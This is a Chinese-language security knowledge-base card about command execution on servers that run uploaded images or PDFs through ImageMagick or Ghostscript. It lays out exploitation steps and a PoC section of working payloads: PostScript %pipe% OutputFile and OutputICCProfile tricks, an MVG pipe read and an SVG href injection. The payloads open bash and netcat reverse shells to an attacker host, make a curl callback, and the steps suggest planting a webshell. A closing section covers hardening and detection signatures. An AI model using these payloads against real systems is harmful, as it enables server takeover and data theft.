---
id: web-generic-file-upload-ghostscript-ps-pipe-command-execution
title: 上传伪装图片/PDF 触发 Ghostscript/ImageMagick 管道执行：PS 的 %pipe% OutputFile、OutputICCProfile 与 MVG image Over '|cmd'
type: scenario
domain: web
path: web/generic/file-upload
technique: ghostscript-imagemagick-pipe-command-execution-via-upload
tags:
- file-upload
- imagemagick
- ghostscript
- postscript
- command-injection
- pipe
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:25:08+08:00'
  notes: 已对照 9127 原文与 img01-19 核对：PS %pipe% 四个 payload（OutputFile putdeviceprops 两式、(w) file、OutputICCProfile .putdeviceparams）及 MVG image Over '|/bin/sh'、SVG xlink:href 内 &quot;|nc 与原文逐字一致；伪装 .gif/.jpg 上传路径与原文一致；原文未给 Ghostscript/ImageMagick 版本区间，未设 affected_versions 正确（卡内已注明成功率取决于版本/SAFER/policy.xml）。dedup 复核：与 web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection（fill url() delegate，PHP Imagick 入口）机制不同，与 CVE-2023-28879 二进制 pwn 卡无关，非同一链；MVG image Over 管道与 ImageTragick 家族有交集但本卡以 GS %pipe% 设备参数为核心且为上传场景，保留合理。未验证点：原文仅有 payload 集与上传说明，无端到端执行截图，未实际复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-ghostscript-ps-pipe-command-execution/
draft: false
kb_aliases:
- Ghostscript RCE
- ImageMagick 管道执行
- '%pipe% 命令执行'
- OutputFile putdeviceprops
- OutputICCProfile 注入
- 图片上传 RCE
---

## 一句话结论

当服务端用 ImageMagick（convert/Imagick 缩略图）或 Ghostscript 处理用户上传的图片/PDF 时，可上传一个内容为 PostScript 的文件（扩展名仍可写成 .gif/.jpg，ImageMagick 按内容魔数识别格式）：在 PS 中通过 `/OutputFile (%pipe%command) currentdevice putdeviceprops`、`/OutputICCProfile (%pipe%command) .putdeviceparams` 或 `(%pipe%command) (w) file` 把设备输出目标设为管道，Ghostscript 会用 shell 执行该命令；同理 MVG 的 `image Over ... '|/bin/sh ...'` 可通过 ImageMagick 的管道读取执行命令。

## 原理

- **PS 的 %pipe% 伪设备**：PostScript/Ghostscript 支持 `%pipe%command` 形式的输出目标，写入时通过 popen 交给 shell 执行。`/OutputFile`（设备参数）和 `/OutputICCProfile` 都接受该类字符串；`putdeviceprops`/`.putdeviceparams` 设置参数后，Ghostscript 在处理/输出阶段即执行命令。
- **为什么伪装扩展名有效**：ImageMagick 识别格式依赖文件内容魔数而非扩展名；`%!PS` 开头的文件即使命名为 test.gif/test.jpg，仍会被当作 PostScript 交给 PS delegate，由 Ghostscript 解析。
- **为什么走 delegate**：ImageMagick 处理 PS/PDF/EPS/MSL 等格式时调用外部 Ghostscript（`gs`）完成渲染；命令在 gs 子进程中被执行，不经过 Web 语言的 system/exec，因此应用层禁用函数无法拦截，执行身份通常是 Web 进程用户。
- **MVG 管道**：MVG/MSL 的 image 原语支持从 `|command` 管道读取图像数据，ImageMagick 直接 popen 该命令，从而执行任意命令（不依赖 Ghostscript 的 %pipe%）。
- **生效前提**：目标 Ghostscript/ImageMagick 未禁用 PS 系列 coder 且未用 policy.xml 限制（如禁用 PS/EPS/PDF/MSL 或 URL/pipe 协议）；较新版本的 SAFER/`-dSAFER` 与默认策略可能阻断 `%pipe%`，因此该手法成功率取决于版本与配置。

## 触发条件

- 应用把用户上传的文件交给 ImageMagick/Ghostscript 处理（头像/图片缩略图、OCR、PDF 预览、格式转换等），且处理发生在服务端。
- 服务端 Ghostscript 版本/配置允许 `%pipe%`（未升级到已封堵版本，或未启用严格 SAFER/策略）；ImageMagick 的 PS/PDF/EPS/MSL coder 未被 policy.xml 禁用。
- 上传接口不校验文件真实类型/魔数，或允许内容可控的文件落盘后再处理。
- 命令以 Web 进程权限执行；需验证执行结果（反弹 shell 或外带）。

## 利用步骤

1. 确认服务端会处理上传文件（上传图片后返回缩略图/转换结果，或错误信息暴露 `convert`/`gs`）。
2. 构造恶意 PostScript 内容，保存为 test.gif 或 test.jpg（也可存成 .ps/.pdf 视上传限制），核心是 `%pipe%` 设置：
   ```postscript
   %!PS
   userdict /setpagedevice undef
   legal
   { null restore } stopped { pop } if
   legal
   mark /OutputFile (%pipe%bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1') currentdevice putdeviceprops
   ```
   或 PDF 形式：`currentdevice null true mark /OutputICCProfile (%pipe%curl http://<dnslog>) .putdeviceparams quit`。
3. 上传该文件并触发服务端处理（打开缩略图/预览、等待定时任务转换）；在监听端或 DNS 日志确认命令执行。
4. 若目标支持 MVG，可改用 `push graphic-context ... image Over 0,0 1,1 '|/bin/sh -i > /dev/tcp/<ip>/<port> 0<&1 2>&1'` 形式。
5. 成功后建立交互 shell 或落地 webshell；清理测试文件。

## PoC

原文给出的 payload（把 yourip/yourport 替换为攻击机）：

```postscript
%!PS
userdict /setpagedevice undef
legal
{ null restore } stopped { pop } if
legal
mark /OutputFile (%pipe%bash -c 'bash -i >& /dev/tcp/yourip/yourport 0>&1') currentdevice putdeviceprops
```

```postscript
%!PS
0 1 300367 {} for
{save restore} stopped {} if
(%pipe%bash -c 'bash -i >& /dev/tcp/yourip/yourport 0>&1') (w) file
```

```postscript
%!PS
currentdevice null true mark /OutputICCProfile (%pipe%curl http://inputburpcollaborator)
.putdeviceparams
quit
```

MVG/MSL 形式（保存为 test.gif 上传）：

```text
push graphic-context
viewbox 0 0 1 1
image Over 0,0 1,1 '|/bin/sh -i > /dev/tcp/yourip/yourport 0<&1 2>&1'
pop graphic-context
```

```xml
<svg width="640px" height="480px" version="1.1" xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="https://example.com/image.jpg&quot;|/bin/nc.traditional yourip yourport -e /bin/bash&quot;"
         x="0" y="0" height="640px" width="480px"/>
</svg>
```

原文仅给出 payload 集与上传路径（未展示端到端执行截图），实际可用性需按目标版本与策略验证。

## 变体与关联

- 变体：输出目标换 `/OutputFile`、`/OutputICCProfile`、`(w) file` 等；命令换反弹 shell、`curl` DNS 外带、下载执行；文件类型换 .gif/.jpg/.pdf/.svg。
- 关联：[[web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection]]——ImageTragick 的 `fill url()` delegate 注入，同为 ImageMagick 处理恶意文件导致命令执行，但入口机制不同（delegate URL 元字符注入 vs PS `%pipe%`/MVG 管道）。
- 关联：[[web-php-reflectionclass-newinstanceargs-imagick-msl-webshell]]（MSL 写 webshell）、[[web-generic-file-upload-svg-imagemagick-text-protocol-file-read]]（SVG text: 文件读取）。
- 边界：policy.xml 禁用 PS/PDF/MSL、升级 Ghostscript 至封堵版本、用独立低权限容器处理文件时失效。

## 检测与防御

- 防御：ImageMagick policy.xml 禁用 PS/EPS/PDF/MSL/MSL 等 coder（或整体禁用 `%pipe%`/URL/管道协议），并限制内存/磁盘/时间；升级 Ghostscript，保持 `-dSAFER` 与最新安全策略。
- 防御：上传文件做真实类型校验（魔数 + 重编码），不把用户可控内容直接交给 ImageMagick/Ghostscript；转换服务放独立容器、非 root、无出网。
- 检测：上传内容含 `%!PS`、`%pipe%`、`putdeviceprops`、`putdeviceparams`、`image Over`、`|/bin/sh`、`/OutputFile`、`/OutputICCProfile` 等特征；转换进程（gs/convert）派生 shell 或 curl/bash 外联，Web 进程启动异常的 gs 子进程。
